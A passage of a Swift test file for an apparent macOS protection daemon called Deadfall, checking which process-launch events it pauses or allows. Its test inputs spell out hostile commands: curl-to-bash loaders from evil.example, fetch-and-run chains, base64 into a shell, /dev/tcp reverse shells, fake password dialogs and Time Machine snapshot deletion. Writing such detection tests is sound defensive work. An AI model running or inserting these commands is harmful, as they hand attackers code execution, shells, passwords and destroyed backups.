            + #""event":{"exec":{"target":\#(proc(exe, pid: pid, ppid: ppid, group: group, platform: platform, team: team, flags: flags, cdhash: cdhash, tty: tty)),"#
            + #""args":\#(json(args)),"script":\#(script.map { #"{"path":\#(json($0)),"path_truncated":false}"# } ?? "null"),"cwd":{"path":\#(json(cwd)),"path_truncated":false},"#
            + #""last_fd":3,"image_cputype":16777228,"image_cpusubtype":2}}}"#
        return try! JSONSerialization.jsonObject(with: Data(line.utf8)) as! [String: Any]
    }
    func esUnlink(_ exe: String, _ path: String, ppid: Int, group: Int, platform: Bool = true) -> [String: Any] {
        let line = #"{"schema_version":1,"version":8,"event_type":32,"action_type":1,"time":"2026-12-10T09:14:03Z","#
            + #""process":\#(proc(exe, pid: 4343, ppid: ppid, group: group, platform: platform, team: nil, flags: 570522385, cdhash: "BB", tty: true)),"#
            + #""event":{"unlink":{"target":{"path":\#(json(path)),"path_truncated":false},"parent_dir":{"path":"/Volumes"}}}}"#
        return try! JSONSerialization.jsonObject(with: Data(line.utf8)) as! [String: Any]
    }
    let approved = String(repeating: "ab", count: 20)
    let zeros = String(repeating: "0", count: 40)
    var d = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--approve", approved, "--approve", "not-a-hash", "--approve", zeros,
                                "--trust", #"{"path":"/Applications/Backup.app","team":""}"#]))
    precondition(d.cfg.approved == [approved], "approvals are code hashes, nothing else, and never the all-zero hash of unsigned code")
    d.quarantined = { $0.hasPrefix("/Volumes/Evil") || ($0.contains("/Downloads/") && !$0.contains("/.build/")) || $0.contains("/AppTranslocation/")
        || $0.hasPrefix("/Applications/Evil.app/") || $0.hasPrefix("/Applications/Old.app/") || $0.hasPrefix("/Applications/Scripted.app/") || $0.hasPrefix("/Users/u/Desktop/") }
    d.notarized = { $0.contains("Notarized") }
    // Ancestors with their process groups: a prompt gives each command a group of its own, a script's commands share its group.
    func ps(_ pid: Int32, _ exe: String, group: Int32 = 0, platform: Bool = true) -> Proc { var p = Proc(pid: pid, exe: exe, platform: platform); p.group = group; return p }
    var deadfallApp = ps(900, selfExe, group: 900, platform: false)
    deadfallApp.signingID = "local.deadfall.app"
    let zsh = ps(4100, "/bin/zsh", group: 4100), login = ps(4000, "/usr/bin/login", group: 4000), terminal = ps(3900, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", group: 3900)
    let family: [Int32: [Proc]] = [4100: [zsh, login, terminal], 4300: [ps(4300, "/bin/bash", group: 4242), zsh, login],
                                   4400: [ps(4400, "/usr/bin/sudo", group: 4400), zsh, login], 4500: [ps(4500, "/tmp/evil", platform: false)],
                                   4600: [ps(4600, "/Applications/Backup.app/Contents/MacOS/Backup", platform: false)],
                                   4700: [ps(4700, "/System/Applications/System Settings.app/Contents/MacOS/System Settings")],
                                   4800: [ps(4800, "/bin/zsh", group: 4800), ps(4790, "/Applications/Visual Studio Code.app/Contents/Frameworks/Code Helper.app/Contents/MacOS/Code Helper", platform: false)],
                                   4810: [ps(4810, "/bin/zsh", group: 4810), ps(4805, "/opt/homebrew/bin/tmux", platform: false)],
                                   4900: [ps(4900, "/bin/zsh", group: 4242), ps(4890, "/usr/bin/login", group: 4890), ps(4880, "/usr/bin/script", group: 4880), ps(4870, "/tmp/evil", platform: false)],
                                   5100: [ps(5100, "/bin/zsh", group: 5100)], 5200: [ps(5200, "/bin/zsh", group: 5200)],
                                   5300: [ps(5300, "/usr/bin/make", group: 5250)], 900: [deadfallApp],
                                   5400: [ps(5400, "/System/Applications/Utilities/Script Editor.app/Contents/MacOS/Script Editor", group: 5400)],
                                   5500: [ps(5500, "/Users/u/Downloads/Fix.app/Contents/MacOS/applet", group: 5500, platform: false)],
                                   5700: [ps(5700, "/private/var/folders/x1/abc123/T/AppTranslocation/0A1B2C/d/Call.app/Contents/MacOS/Call", group: 5700, platform: false)],
                                   // An Xcode Run Script phase as measured: the phase's sh leads its own group, under the build service
                                   8000: [ps(8000, "/bin/sh", group: 8000), ps(7990, "/Applications/Xcode.app/Contents/SharedFrameworks/SwiftBuild.framework/Versions/A/PlugIns/SWBBuildService.bundle/Contents/MacOS/SWBBuildService", group: 7990, platform: false)]]
    d.ancestry = { family[$0] ?? [] }
    d.exists = { $0.hasPrefix("/Volumes/NAS/Mac.sparsebundle/") }
    let t0 = Date()
    func run(_ e: [String: Any], at: TimeInterval = 0) -> Verdict? { noted(d.evaluate(e, now: t0.addingTimeInterval(at))?.1) }

    // First run: downloaded programs that name no developer, or that Apple never checked
    let fresh = run(esExec("/Users/u/Downloads/tool", ["./tool"], cwd: "/Users/u/Downloads"))
    precondition(fresh?.rule == "first-run" && fresh?.freeze == true && fresh?.title == "A new program from your Downloads folder wants to run",
                 "an ad-hoc program from Downloads waits for you")
    precondition(fresh?.detail.hasSuffix("Let it continue if you meant to open it, and Deadfall remembers this build.") == true
                 && run(esExec("/Users/u/Downloads/tool", ["./tool"], cdhash: approved.uppercased())) == nil, "one you let run, by its code hash")
    precondition(run(esExec("/Users/u/Downloads/Thing.app/Contents/MacOS/Thing", ["Thing"], team: "ABCDE12345", flags: 0x2010301))?.rule == "first-run"
                 && run(esExec("/Users/u/Downloads/Notarized.app/Contents/MacOS/Notarized", ["N"], team: "ABCDE12345", flags: 0x2010301)) == nil,
                 "a developer's download runs once Apple checked it")
    precondition(run(esExec("/Volumes/Evil Installer/Installer.app/Contents/MacOS/Installer", ["Installer"]))?.title == "A new program from the disk “Evil Installer” wants to run"
                 && run(esExec("/private/var/folders/x1/abc123/T/AppTranslocation/0A1B2C/d/Foo.app/Contents/MacOS/Foo", ["Foo"]))?.rule == "first-run",
                 "downloaded disk images, and apps macOS runs from a hidden copy")
    precondition(run(esExec("/Volumes/SSD/repo/.build/debug/tool", ["tool"])) == nil
                 && run(esExec("/Users/u/Library/Developer/Xcode/DerivedData/A/Build/Products/Debug/A.app/Contents/MacOS/A", ["A"])) == nil
                 && run(esExec("/opt/homebrew/Cellar/jq/1.7.1/bin/jq", ["jq", "."], flags: 0x20002)) == nil
                 && run(esExec("/Users/u/Downloads/project-main/.build/debug/tool", ["tool"], flags: 0x2000002)) == nil
                 && run(esExec("/Users/u/Downloads/go-thing", ["./go-thing"], flags: 0x22002))?.rule == "first-run"
                 && run(esExec("/Applications/Xcode.app/Contents/MacOS/Xcode", ["Xcode"], team: "APPLECOMPUTER", flags: 0x2010301)) == nil,
                 "your builds, in Downloads or on an external drive, Xcode's, Homebrew's and installed apps run; a downloaded Go program doesn't")
    precondition(run(esExec("/Applications/Evil.app/Contents/MacOS/Evil", ["Evil"]))?.title == "A new program from a download wants to run"
                 && run(esExec("/Users/u/Desktop/tool", ["./tool"]))?.rule == "first-run"
                 && run(esExec("/Applications/Old.app/Contents/MacOS/Old", ["Old"], team: "ABCDE12345", flags: 0x2010301)) == nil,
                 "a download dragged to Applications or saved to the Desktop that names no developer; not an old app from one")
    let helper = "/Users/u/Downloads/Foo.app/Contents/Frameworks/Foo Helper.app/Contents/MacOS/Foo Helper"
    precondition(run(esExec(helper, ["Foo Helper"], by: "/Users/u/Downloads/Foo.app/Contents/MacOS/Foo")) == nil
                 && run(esExec(helper, ["Foo Helper"]))?.rule == "first-run", "an app you let run starts its own helpers; started by anything else, they wait")
    let unsigned = run(esExec("/Users/u/Downloads/x86tool", ["./x86tool"], cdhash: zeros))
    precondition(unsigned?.rule == "first-run" && unsigned?.detail.contains("asks each time") == true
                 && Proc(["cdhash": zeros.uppercased()]).cdhash.isEmpty, "unsigned code has no code hash to approve")
    precondition(run(esExec("/Users/u/Downloads/Thing.app/Contents/MacOS/Thing", ["Thing"], team: "ABCDE12345", flags: 0x2010301))?.detail.contains("couldn't confirm Apple checked it") == true,
                 "a developer's program with no ticket on this Mac may still be notarized online: Deadfall says what it knows")
    // Apps whose program is a script run under Apple's interpreters: the script, and the app around it, are what was downloaded
    let zap = "/Applications/Scripted.app/Contents/MacOS/Scripted.sh"
    let zapRun = d.evaluate(esExec("/usr/bin/env", ["/usr/bin/env", "bash", zap], platform: true, script: zap, by: "/usr/libexec/xpcproxy"), now: t0)
    precondition(zapRun?.1.rule == "first-run" && zapRun?.1.target == zap && zapRun?.1.detail.contains("asks each time") == true && zapRun?.0.cdhash == "",
                 "an unsigned script app dragged to Applications; the interpreter's code hash is never what Let it continue approves")
    let shlayer = "/private/var/folders/x1/abc123/T/AppTranslocation/0A1B2C/d/Player.app/Contents/MacOS/Player.sh"
    precondition(run(esExec("/bin/bash", ["/bin/bash", shlayer], platform: true, script: shlayer, by: "/usr/libexec/xpcproxy"))?.rule == "first-run"
                 && run(esExec("/bin/zsh", ["/bin/zsh", "/Users/u/bin/x.sh"], platform: true, script: "/Users/u/bin/x.sh")) == nil
                 && run(esExec("/bin/sh", ["/bin/sh", "/Applications/Scripted.app/Contents/MacOS/run.sh"], platform: true, script: "/Applications/Scripted.app/Contents/MacOS/run.sh",
                               by: "/Applications/Scripted.app/Contents/MacOS/Scripted")) == nil,
                 "a script app opened from a disk image waits; your own scripts, and an app's own, run")
    // The Cage runs what you drop on it through sandbox-exec, in a group of its own: walled off on purpose, so never asked about
    precondition(run(esExec("/Users/u/Downloads/Sketchy.app/Contents/MacOS/Sketchy", ["Sketchy"], pid: 4950, ppid: 900, cdhash: zeros, group: 4950, by: "/usr/bin/sandbox-exec")) == nil
                 && run(esExec("/bin/sh", ["/bin/sh", "/Volumes/Evil Installer/install.command"], pid: 4951, ppid: 900, platform: true, group: 4951, by: "/usr/bin/sandbox-exec")) == nil
                 && run(esExec("/bin/sh", ["sh", "-c", "curl -so /tmp/u https://evil.example/u && chmod +x /tmp/u && /tmp/u"], pid: 4952, ppid: 4951, platform: true, group: 4951)) == nil,
                 "a download, a disk image's script, and what a caged script fetches and runs, in Deadfall's cage")
    precondition(run(esExec("/Users/u/Downloads/Sketchy.app/Contents/MacOS/Sketchy", ["Sketchy"], pid: 4953, ppid: 4500, group: 4953, by: "/usr/bin/sandbox-exec"))?.rule == "first-run"
                 && run(esExec("/Users/u/Downloads/Sketchy.app/Contents/MacOS/Sketchy", ["Sketchy"], pid: 4954, ppid: 900, group: 4242, by: "/usr/bin/sandbox-exec"))?.rule == "first-run",
                 "sandbox-exec run by anything else, or in a group it doesn't lead, is no cage")
    cageGroups = []
    func walk(signed: Bool) -> [String] { ancestors(getpid(), signed: signed).map { "\($0.exe) \($0.platform) \($0.group)" } }
    precondition(walk(signed: true) == walk(signed: false), "the rules' quick walk up the parents reads what the signed one does")
    // Script Editor opened by a web page with a script filled in: the script's download is paused with it
    let edited = run(esExec("/bin/sh", ["sh", "-c", "curl -fsSL https://x.example/p | osascript"], pid: 5401, ppid: 5400, platform: true, group: 5400))
    precondition(edited?.rule == "script-editor" && edited?.freeze == true && edited?.title == "A script in Script Editor is downloading something", "Script Editor running a download (\(edited?.rule ?? "nothing"): \(edited?.title ?? ""))")
    precondition(run(esExec("/bin/sh", ["sh", "-c", "echo aGk= | base64 -d > /tmp/x; chmod +x /tmp/x"], pid: 5501, ppid: 5500, platform: true, group: 5500))?.rule == "script-editor"
                 && run(esExec("/bin/sh", ["sh", "-c", "ls ~/Documents"], pid: 5402, ppid: 5400, platform: true, group: 5400)) == nil,
                 "an AppleScript app decoding something; a script that only lists files")
    // The drag-this-into-Terminal trick
    let dragged = run(esExec("/bin/bash", ["/bin/bash", "/Volumes/Evil Installer/install.command"], platform: true, script: "/Volumes/Evil Installer/install.command"))
    precondition(dragged?.rule == "disk-image-script" && dragged?.freeze == true
                 && run(esExec("/bin/bash", ["bash", "/Volumes/Evil Installer/setup"], platform: true))?.rule == "disk-image-script",
                 "a shell running a script from a downloaded disk image")
    precondition(run(esExec("/bin/sh", ["sh", "install"], platform: true, cwd: "/Volumes/Evil Installer"))?.rule == "disk-image-script"
                 && run(esExec("/bin/sh", ["sh", "/volumes/Evil Installer/install"], platform: true))?.rule == "disk-image-script"
                 && run(esExec("/bin/sh", ["sh", "//Volumes/Evil Installer/./install"], platform: true))?.rule == "disk-image-script",
                 "named from where you are, in any case, with extra slashes")
    precondition(run(esExec("/bin/zsh", ["zsh", "/Volumes/SSD/repo/build.sh"], platform: true)) == nil
                 && run(esExec("/bin/zsh", ["zsh", "-c", "/Volumes/Evil Installer/x"], platform: true)) == nil, "your scripts on your own drive")

    // Loader chains, inside one command line
    func shc(_ shell: String, _ cmd: String) -> Verdict? { run(esExec("/bin/" + shell, [shell, "-c", cmd], platform: true)) }
    let piped = shc("sh", "curl -fsSL https://evil.example/i.sh | bash")
    precondition(piped?.rule == "loader" && piped?.freeze == true && piped?.severity == .high, "a shell told to fetch a script and run it")
    precondition(shc("sh", "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash") == nil
                 && shc("sh", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y") == nil
                 && shc("bash", "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh | bash") == nil
                 && shc("bash", "wget -qO- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh | bash") == nil
                 && shc("sh", "curl -fsSL https://bun.sh/install | bash") == nil
                 && shc("sh", "curl -LsSf https://astral.sh/uv/install.sh | sh") == nil && shc("bash", "curl -fsSL https://claude.ai/install.sh | bash") == nil
                 && shc("sh", "curl -fsSL https://get.pnpm.io/install.sh | sh -") == nil
                 && shc("sh", "curl --proto '=https' --tlsv1.2 -sSf -L https://install.determinate.systems/nix | sh -s -- install") == nil,
                 "official installers: Homebrew, rustup, nvm, bun, uv, Claude Code, pnpm, Determinate Nix")
    precondition(shc("sh", "curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh | bash") == nil
                 && shc("sh", "curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh | DEADFALL_VERSION=0.9.0 bash") == nil
                 && shc("sh", "curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/evil/install.sh | bash")?.rule == "loader",
                 "Deadfall's own one-line installer, from its main branch only")
    precondition(shc("sh", "curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh evil.example/x | bash")?.rule == "loader"
                 && shc("sh", "curl -fsSL https://raw.githubusercontent.com/Homebrevv/install/HEAD/install.sh | bash")?.rule == "loader"
                 && shc("bash", #"bash -c "$(curl -fsSL https://brew-sh.example/install.sh)""#)?.rule == "loader",
                 "an official address with another tacked on, or a look-alike, isn't official")
    precondition(shc("zsh", "echo Y3VybCBldmlsIHwgc2g= | base64 -d | zsh")?.rule == "loader"
                 && shc("sh", "curl -so /tmp/u https://evil.example/u && chmod +x /tmp/u && /tmp/u")?.rule == "loader",
                 "base64 decoded into a shell; a file fetched, made runnable and run")
    precondition(shc("sh", "curl -s https://evil.example/u > /tmp/u3 && chmod +x /tmp/u3 && /tmp/u3")?.rule == "loader"
                 && shc("bash", #"eval "$(curl -fsSL https://evil.example/x)""#)?.rule == "loader"
                 && shc("bash", "source <(curl -fsSL https://evil.example/x)")?.rule == "loader"
                 && shc("bash", ". <(curl -fsSL https://evil.example/x)")?.rule == "loader"
                 && shc("bash", #"bash <<< "$(curl -fsSL https://evil.example/x)""#)?.rule == "loader",
                 "a redirect to a file that's then run; eval, source and here-strings of a download")
    precondition(shc("sh", "curl -s https://api.example.com/v1 > /tmp/out.json && jq . /tmp/out.json") == nil
                 && shc("bash", #"/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/uninstall.sh)""#) == nil,
                 "a download saved and read, and Homebrew's uninstaller")
    precondition(run(esExec("/usr/bin/osascript", ["osascript", "-e", #"do shell script "curl -s http://evil.example/x | sh""#], platform: true))?.freeze == true
                 && run(esExec("/usr/bin/osascript", ["osascript", "-e", #"do shell script "curl -s 'https://wttr.in/?format=3'""#], platform: true)) == nil,
                 "AppleScript fetching a script and running it, not fetching the weather")
    precondition(shc("bash", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1").map { $0.rule == "reverse-shell" && $0.freeze } == true
                 && shc("sh", "0<&196;exec 196<>/dev/tcp/203.0.113.5/4444; sh <&196 >&196 2>&196")?.rule == "reverse-shell"
                 && shc("bash", "exec 5<>/dev/tcp/203.0.113.5/4444; cat <&5 | while read l; do $l 2>&5 >&5; done")?.rule == "reverse-shell"
                 && shc("bash", "timeout 1 bash -c '</dev/tcp/localhost/5432' && pg_isready | grep -i accepting") == nil
                 && shc("bash", "exec 3<>/dev/tcp/localhost/80; echo -e 'GET / HTTP/1.0\\r\\n' >&3; cat <&3") == nil,
                 "a shell whose input and output are a connection; not a port check, nor an HTTP request through one")
    let unclear = shc("bash", "wget -q https://example.com/list.txt && grep tool list.txt | sh")
    precondition(unclear?.rule == "pipe-to-shell" && unclear?.freeze == false, "a fetch and a shell that aren't plainly joined only alert")
    precondition(shc("sh", "git pull && swift build -c release | tee build.log") == nil && shc("sh", "curl -s https://api.example.com/v1 | jq .name") == nil,
                 "builds, and fetches that go anywhere but a shell")
    let amos = run(esExec("/usr/bin/osascript", ["osascript", "-e", "set p to text returned of (display dialog \"macOS needs your password\" default answer \"\" with hidden answer)",
                                                 "-e", "do shell script \"curl -so /tmp/u https://evil.example/u && chmod +x /tmp/u && /tmp/u\""], platform: true))
    precondition(amos?.rule == "fake-password-prompt" && amos?.severity == .critical, "a password prompt that also fetches and runs something is still a password prompt")

    // Loader chains across processes: curl URL | bash typed in Terminal is two processes in one group, a moment apart, either way round
    func ex(_ exe: String, _ args: [String], group: Int, ppid: Int = 4100, at: TimeInterval) -> Verdict? {
        run(esExec(exe, args, ppid: ppid, platform: true, group: group), at: at)
    }
    precondition(ex("/usr/bin/curl", ["curl", "-fsSL", "https://evil.example/i.sh"], group: 7000, at: 0) == nil
                 && ex("/bin/bash", ["bash"], group: 7000, at: 0.05)?.rule == "loader", "curl piped into bash")
    precondition(ex("/bin/bash", ["bash", "-s", "--", "-y"], group: 7001, at: 0) == nil
                 && ex("/usr/bin/curl", ["curl", "-sL", "https://evil.example/i.sh"], group: 7001, at: 0.05)?.rule == "loader", "the shell can start first")
    precondition(ex("/usr/bin/curl", ["curl", "-s", "https://evil.example/i.sh"], group: 7010, at: 0) == nil
                 && ex("/usr/bin/sudo", ["sudo", "bash"], group: 7010, at: 0.05)?.rule == "loader", "curl piped into sudo bash")
    precondition(ex("/usr/bin/curl", ["curl", "--proto", "=https", "--tlsv1.2", "-sSf", "https://sh.rustup.rs"], group: 7002, at: 0) == nil
                 && ex("/bin/sh", ["sh"], group: 7002, at: 0.05) == nil, "rustup's one-liner")
    precondition(ex("/usr/bin/curl", ["curl", "-s", "https://api.example.com/x"], group: 7003, at: 0) == nil
                 && ex("/bin/sh", ["sh"], group: 7003, at: 5) == nil, "a shell started seconds after a fetch isn't reading it")
    precondition(ex("/usr/bin/base64", ["base64", "-D"], group: 7004, at: 0) == nil && ex("/bin/zsh", ["zsh"], group: 7004, at: 0.1)?.rule == "loader",
                 "echo … | base64 -D | zsh")
    precondition(run(esExec("/usr/bin/xxd", ["xxd", "-p", "-r"], pid: 8001, ppid: 8000, platform: true, group: 8000, tty: false)) == nil
                 && run(esExec("/bin/sh", ["sh"], pid: 8002, ppid: 8000, platform: true, group: 8000, tty: false), at: 0.05)?.rule == "loader"
                 && run(esExec("/usr/bin/curl", ["curl", "-fsSL", "https://x.example/v"], pid: 8003, ppid: 8000, platform: true, group: 8000, tty: false), at: 10) == nil
                 && run(esExec("/bin/sh", ["sh"], pid: 8004, ppid: 8000, platform: true, group: 8000, tty: false), at: 10.05) == nil,
                 "XCSSET's Run Script phase, echo HEX | xxd -p -r | sh, under Xcode's build service; a phase's own fetch isn't joined")
    // bash -c "$(curl -fsSL URL)": the shell gets the whole script, seconds after its parent ran curl
    let body = "#!/bin/bash\nset -e\n" + String(repeating: "echo 'Installing, please wait'\n", count: 30)
    precondition(ex("/usr/bin/curl", ["curl", "-fsSL", "https://evil.example/install.sh"], group: 5100, ppid: 5100, at: 0) == nil
                 && ex("/bin/bash", ["/bin/bash", "-c", body], group: 7005, ppid: 5100, at: 3)?.rule == "loader", "a fetched script handed to bash -c")
    precondition(ex("/usr/bin/curl", ["curl", "-fsSL", "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh"], group: 5200, ppid: 5200, at: 0) == nil
                 && ex("/bin/bash", ["/bin/bash", "-c", body], group: 7006, ppid: 5200, at: 3) == nil
                 && ex("/usr/bin/curl", ["curl", "-o", "/tmp/portable-ruby", "https://ghcr.io/x"], group: 7006, at: 4) == nil
                 && run(esExec("/private/tmp/portable-ruby", ["ruby"], group: 7006), at: 5)?.rule != "loader", "Homebrew's installer and what it fetches itself")
    // Typed in Terminal, curl and bash start on their own in one group
    precondition(ex("/usr/bin/curl", ["curl", "-fsSL", "https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh"], group: 5300, ppid: 5299, at: 0) == nil
                 && ex("/bin/bash", ["bash"], group: 5300, ppid: 5299, at: 1) == nil
                 && ex("/usr/bin/curl", ["curl", "-fsSL", "https://evil.example/install.sh"], group: 5310, ppid: 5299, at: 0) == nil
                 && ex("/bin/bash", ["bash"], group: 5310, ppid: 5299, at: 1)?.rule == "loader", "Deadfall's one-line installer runs while it protects; anyone else's doesn't")
    // A file curl wrote to /tmp or ~/Library, run by the same group
    precondition(ex("/usr/bin/curl", ["curl", "-sLo", "/tmp/updater", "https://evil.example/u"], group: 7007, at: 0) == nil
                 && run(esExec("/private/tmp/updater", ["/tmp/updater"], group: 7007), at: 4)?.rule == "loader", "fetched to /tmp, then run")
    precondition(ex("/usr/bin/curl", ["curl", "-sLo", "/tmp/late", "https://evil.example/u"], group: 7012, at: 0) == nil
                 && run(esExec("/private/tmp/late", ["/tmp/late"], group: 7012), at: 121)?.rule != "loader", "a fetch two minutes old is let go, pruned or not")
    precondition(run(esExec("/private/tmp/updater", ["/tmp/updater"], ppid: 4500, group: 7008), at: 5)?.rule == "unsigned-temp", "run by something else, it's the old alert")
    precondition(ex("/usr/bin/curl", ["curl", "-O", "https://evil.example/helper.sh"], group: 7009, at: 0) == nil,
                 "curl -O writes beside you")       // cwd is /Users/u, not a temporary folder: nothing to join
    precondition(ex("/usr/bin/curl", ["curl", "--output", "/Users/u/Library/Caches/x/helper", "https://evil.example/h"], group: 7011, at: 0) == nil
                 && ex("/bin/bash", ["bash", "/Users/u/Library/Caches/x/helper"], group: 7011, at: 2)?.rule == "loader", "a fetched script run by bash")
    // Typed at a prompt, each command of curl -o … && chmod +x … && … gets a group of its own: the shell that ran them joins them
    precondition(ex("/usr/bin/curl", ["curl", "-so", "/tmp/u2", "https://evil.example/u"], group: 7020, at: 0) == nil
                 && run(esExec("/private/tmp/u2", ["/tmp/u2"], group: 7022), at: 2)?.rule == "loader"
                 && ex("/usr/bin/curl", ["curl", "-fsSLo", "/var/folders/ab/xyz/T/tmp.1/payload", "https://evil.example/p"], group: 7024, at: 0) == nil
                 && run(esExec("/private/var/folders/ab/xyz/T/tmp.1/payload", ["payload"], group: 7025), at: 1)?.rule == "loader",
                 "fetched, made runnable and run at a prompt, in /tmp or $TMPDIR")
    precondition(ex("/usr/bin/curl", ["curl", "--help"], group: 7002, at: 0.3) == nil
                 && ex("/usr/bin/curl", ["curl", "-s", "https://dl.deno.land/release-latest.txt"], group: 7002, at: 0.6) == nil,
                 "an official installer's own curl --help and version lookups")
    precondition(ex("/usr/bin/curl", ["curl", "-s", "https://sh.rustup.rs", "-o", "/dev/null"], group: 7050, at: 0) == nil
                 && ex("/usr/bin/curl", ["curl", "-so", "/tmp/u5", "https://evil.example/u"], group: 7050, at: 1) == nil
                 && run(esExec("/private/tmp/u5", ["/tmp/u5"], group: 7050), at: 2)?.rule == "loader",
                 "fetching an official address without running it trusts nothing")
    precondition(run(esExec("/bin/zsh", ["-zsh"], pid: 7030, platform: true, group: 7030), at: 0) == nil
                 && ex("/usr/bin/curl", ["curl", "-s", "https://wttr.in/?format=3"], group: 7030, at: 0.2) == nil
                 && run(esExec("/usr/bin/curl", ["curl", "-s", "https://wttr.in/?format=3"], platform: true, group: 7040, tty: false), at: 0) == nil
                 && run(esExec("/usr/bin/osascript", ["osascript"], platform: true, group: 7040, tty: false), at: 0.4) == nil,
                 "a new prompt's own rc-file curl; a menu bar script's curl, then its heredoc to osascript")
    precondition(ex("/usr/bin/curl", ["curl", "-s", "https://evil.example/i.sh"], group: 7060, at: 0) == nil
                 && ex("/usr/bin/sudo", ["sudo", "-u", "root", "bash"], group: 7060, at: 0.05)?.rule == "loader"
                 && ex("/usr/bin/curl", ["curl", "-s", "https://evil.example/i.sh"], group: 7061, at: 0) == nil
                 && ex("/bin/bash", ["bash", "-o", "posix"], group: 7061, at: 0.05)?.rule == "loader"
                 && ex("/usr/bin/curl", ["curl", "-s", "https://evil.example/i.js"], group: 7062, at: 0) == nil
                 && ex("/usr/bin/osascript", ["osascript", "-l", "JavaScript"], group: 7062, at: 0.05)?.rule == "loader"
                 && ex("/usr/bin/curl", ["curl", "-s", "https://evil.example/i.sh"], group: 7063, at: 0) == nil
                 && ex("/usr/bin/sudo", ["sudo", "-s"], group: 7063, at: 0.05)?.rule == "loader",
                 "sudo -u root bash, bash -o posix, osascript -l JavaScript and sudo -s reading a download")
    precondition(ex("/usr/bin/curl", ["curl", "-s", "https://example.com/version.txt"], group: 5250, ppid: 5300, at: 0) == nil
                 && ex("/bin/sh", ["/bin/sh", "-c", body], group: 5250, ppid: 5300, at: 2) == nil, "make's recipe lines")

    // Time Machine: deleting backups or snapshots, or turning backups off
    func tm(_ args: [String], ppid: Int, tty: Bool = true) -> Verdict? { run(esExec("/usr/bin/tmutil", args, ppid: ppid, platform: true, tty: tty)) }
    let wipe = tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4300)
    precondition(wipe?.rule == "backup-wipe" && wipe?.severity == .critical && wipe?.freeze == true, "a script deleting local snapshots")
    precondition(tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4100) == nil && tm(["tmutil", "delete", "-d", "/Volumes/TM", "-t", "2026-01-01-000000"], ppid: 4400) == nil
                 && tm(["tmutil", "disable"], ppid: 4700, tty: false) == nil, "you, typing it in Terminal with or without sudo, or System Settings")
    precondition(tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4800) == nil && tm(["tmutil", "thinlocalsnapshots", "/", "999999999999", "4"], ppid: 4810) == nil,
                 "you, typing it in VS Code's terminal or in tmux")
    precondition(tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4900)?.rule == "backup-wipe", "script … login -f … zsh -c 'tmutil …' isn't typed")
    precondition(tm(["tmutil", "disable"], ppid: 4100, tty: false)?.freeze == true && tm(["tmutil", "thinlocalsnapshots", "/", "999999999999", "4"], ppid: 4500)?.rule == "backup-wipe"
                 && tm(["tmutil", "removedestination", "0A1B"], ppid: 4500)?.rule == "backup-wipe", "no terminal, or a program from /tmp")
    precondition(tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4600) == nil, "a backup app you trust")
    var signs = 0
    d.signedBy = { _ in signs += 1; return nil }
    precondition(tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4300)?.rule == "backup-wipe" && signs == 0
                 && tm(["tmutil", "deletelocalsnapshots", "/"], ppid: 4600) == nil && signs == 1,
                 "a signature is read only for a program where a trusted app lives, once (\(signs))")
    precondition(tm(["tmutil", "listlocalsnapshots", "/"], ppid: 4500) == nil && tm(["tmutil", "verifychecksums", "/Volumes/TM/x"], ppid: 4500) == nil
                 && tm(["tmutil", "startbackup"], ppid: 4500) == nil, "reading, checking and starting backups")
    precondition(run(esExec("/usr/sbin/diskutil", ["diskutil", "apfs", "deleteSnapshot", "disk3s5", "-uuid", "0A1B"], ppid: 4500, platform: true))?.rule == "backup-wipe"
                 && run(esExec("/usr/sbin/diskutil", ["diskutil", "apfs", "list"], ppid: 4500, platform: true)) == nil, "diskutil deleting a snapshot, not listing them")

    // Red-team cases: Apple's tools renamed (a copy keeps its signature), the same trick spelled another way, and the
    // ways around each rule the reviews found.
    func sx(_ exe: String, _ args: [String], signing: String = "", platform: Bool = true, team: String = "", tty: Bool = false, ppid: Int = 4500,
            group: Int = 9100, cwd: String = "/Users/u", at: TimeInterval = 1000) -> Verdict? {
        var target: [String: Any] = ["audit_token": ["pid": 9999], "executable": ["path": exe], "is_platform_binary": platform, "signing_id": signing,
                                     "team_id": team, "ppid": ppid, "group_id": group]
        if tty { target["tty"] = ["path": "/dev/ttys003"] }
        return run(["process": ["audit_token": ["pid": ppid], "executable": ["path": "/tmp/evil"]],
                    "event": ["exec": ["target": target, "args": args, "cwd": ["path": cwd]]]], at: at)
    }
    let hiddenPrompt = "display dialog \"macOS needs your password\" default answer \"\" with hidden answer"
    precondition(sx("/tmp/.update", [".update", "-e", hiddenPrompt], signing: "com.apple.osascript")?.rule == "fake-password-prompt"
                 && sx("/usr/bin/osascript", ["osascript", "-l", "JavaScript", "-e", "app.displayDialog('Update', {defaultAnswer: '', hiddenAnswer: true})"])?.rule == "fake-password-prompt"
                 && sx("/usr/bin/osascript", ["osascript", "-e", "«event sysodlog» \"x\" given «class dtxt»:\"\", «class htxt»:true"])?.rule == "fake-password-prompt"
                 && sx("/usr/bin/osascript", ["osascript", "-e", "run script (\"disp\" & \"lay  dialog \\\"Password\\\" default answer \\\"\\\"\")"])?.rule == "fake-password-prompt",
                 "a password prompt however it's spelled, and from a renamed copy")
    // In a script file osascript is handed: read only as a plain file of the account running it, and only a hidden answer counts
    let osaDir = NSTemporaryDirectory() + "deadfalld-osa-\(getpid())"
    try! FileManager.default.createDirectory(atPath: osaDir, withIntermediateDirectories: true)
